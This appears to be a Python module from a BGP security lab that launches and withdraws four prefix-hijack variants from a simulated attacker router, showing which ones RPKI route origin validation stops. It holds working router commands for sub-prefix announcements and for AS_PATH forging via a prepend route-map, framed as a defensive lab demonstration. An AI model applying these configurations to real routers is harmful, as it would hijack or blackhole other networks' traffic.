"""BGP hijack attacks launched from the attacker AS65030 (router A-R).

The lab reproduces several prefix-hijack variants. They differ in *what* A-R
announces and therefore in how RPKI/ROV reacts:

=================  ============================  =====================  =======================
Attack             A-R announces                 RPKI state at T-A      Stopped by ROV?
=================  ============================  =====================  =======================
subprefix          198.51.100.0/25               Invalid (origin+len)   yes  (main scenario)
exact              198.51.100.0/24 as AS65030     Invalid (origin)       yes
subprefix-spoof    198.51.100.0/25 path 65030 65010  Invalid (maxLength) yes  (maxLength still bites)
origin-spoof       198.51.100.0/24 path 65030 65010  Valid              NO - ROV's blind spot
=================  ============================  =====================  =======================

``origin-spoof`` forges the AS_PATH so the prefix looks as if AS65010 (the real
owner) originated it. ROV only checks the *origin* AS, so the forged route is
classified Valid and ROV does not drop it (report, "Limits": a faked origin
needs BGPsec or ASPA, not ROV).
"""
from __future__ import annotations

from dataclasses import dataclass

from .lab import ATTACKER_AS, Lab

T_A_PEER_OF_ATTACKER = "192.0.2.8"   # the T-A side of the A-R <-> T-A link


@dataclass(frozen=True)
class Attack:
    key: str
    title: str
    prefix: str
    spoof_origin: int | None          # AS to prepend so it becomes the apparent origin
    expected_state: str               # expected RPKI state at T-A
    rov_stops: bool
    description: str


ATTACKS: dict[str, Attack] = {
    "subprefix": Attack(
        "subprefix", "Sub-prefix hijack (/25)", "198.51.100.0/25", None,
        "invalid", True,
        "A-R announces a more-specific /25 of the victim's /24. A longer match always "
        "wins routing, so without ROV the traffic goes to the attacker. RPKI: wrong "
        "origin AND /25 beyond maxLength 24 -> Invalid -> dropped by ROV."),
    "exact": Attack(
        "exact", "Exact-prefix hijack (/24, wrong origin)", "198.51.100.0/24", None,
        "invalid", True,
        "A-R originates the victim's exact /24 from AS65030. RPKI: the ROA allows only "
        "AS65010 for this /24 -> wrong origin -> Invalid -> dropped by ROV."),
    "subprefix-spoof": Attack(
        "subprefix-spoof", "Spoofed-origin sub-prefix (/25)", "198.51.100.0/25", 65010,
        "invalid", True,
        "A-R announces the /25 but forges the AS_PATH to look like AS65010 is the origin. "
        "The origin now matches the ROA, but /25 is still longer than maxLength 24 -> "
        "Invalid. maxLength protects against spoofed-origin more-specifics."),
    "origin-spoof": Attack(
        "origin-spoof", "Origin spoofing (/24, forged AS_PATH)", "198.51.100.0/24", 65010,
        "valid", False,
        "A-R announces the victim's /24 with a forged AS_PATH '65030 65010', so the route "
        "looks as if AS65010 originated it. ROV only validates the origin, so it marks the "
        "route VALID and does NOT drop it. This is ROV's documented blind spot: stopping it "
        "needs AS_PATH security (BGPsec / ASPA)."),
}


def _spoof_name(prefix: str) -> str:
    return "SPOOF-" + prefix.replace(".", "_").replace("/", "_")


def launch(lab: Lab, attack: Attack | str) -> Attack:
    """Start an attack from A-R. Returns the Attack that was launched."""
    atk = attack if isinstance(attack, Attack) else ATTACKS[attack]
    cmds = ["conf t", f"ip route {atk.prefix} Null0",
            f"router bgp {ATTACKER_AS}", "address-family ipv4 unicast",
            f"network {atk.prefix}", "exit-address-family", "exit"]
    lab.vtysh("A-R", *cmds)
    if atk.spoof_origin:
        pl = _spoof_name(atk.prefix)
        lab.vtysh(
            "A-R", "conf t",
            f"ip prefix-list {pl} seq 5 permit {atk.prefix}",
            "route-map SPOOF-OUT permit 10",
            f"match ip address prefix-list {pl}",
            f"set as-path prepend {atk.spoof_origin}",
            "exit",
            "route-map SPOOF-OUT permit 20",
            "exit",
            f"router bgp {ATTACKER_AS}", "address-family ipv4 unicast",
            f"neighbor {T_A_PEER_OF_ATTACKER} route-map SPOOF-OUT out",
            "exit-address-family", "exit")
    return atk


def withdraw(lab: Lab, attack: Attack | str | None = None) -> None:
    """Stop an attack (or every known attack prefix if ``attack`` is None)."""
    targets = [attack] if attack is not None else list(ATTACKS.values())
    for a in targets:
        atk = a if isinstance(a, Attack) else ATTACKS[a]
        lab.vtysh("A-R", "conf t",
                  f"router bgp {ATTACKER_AS}", "address-family ipv4 unicast",
                  f"no neighbor {T_A_PEER_OF_ATTACKER} route-map SPOOF-OUT out",
                  f"no network {atk.prefix}", "exit-address-family", "exit")
        lab.vtysh("A-R", "conf t", f"no ip route {atk.prefix} Null0", "exit")
        if atk.spoof_origin:
            lab.vtysh("A-R", "conf t", f"no ip prefix-list {_spoof_name(atk.prefix)}", "exit")
    # tidy up the spoof route-map
    lab.vtysh("A-R", "conf t", "no route-map SPOOF-OUT", "exit")


def withdraw_all(lab: Lab) -> None:
    withdraw(lab, None)
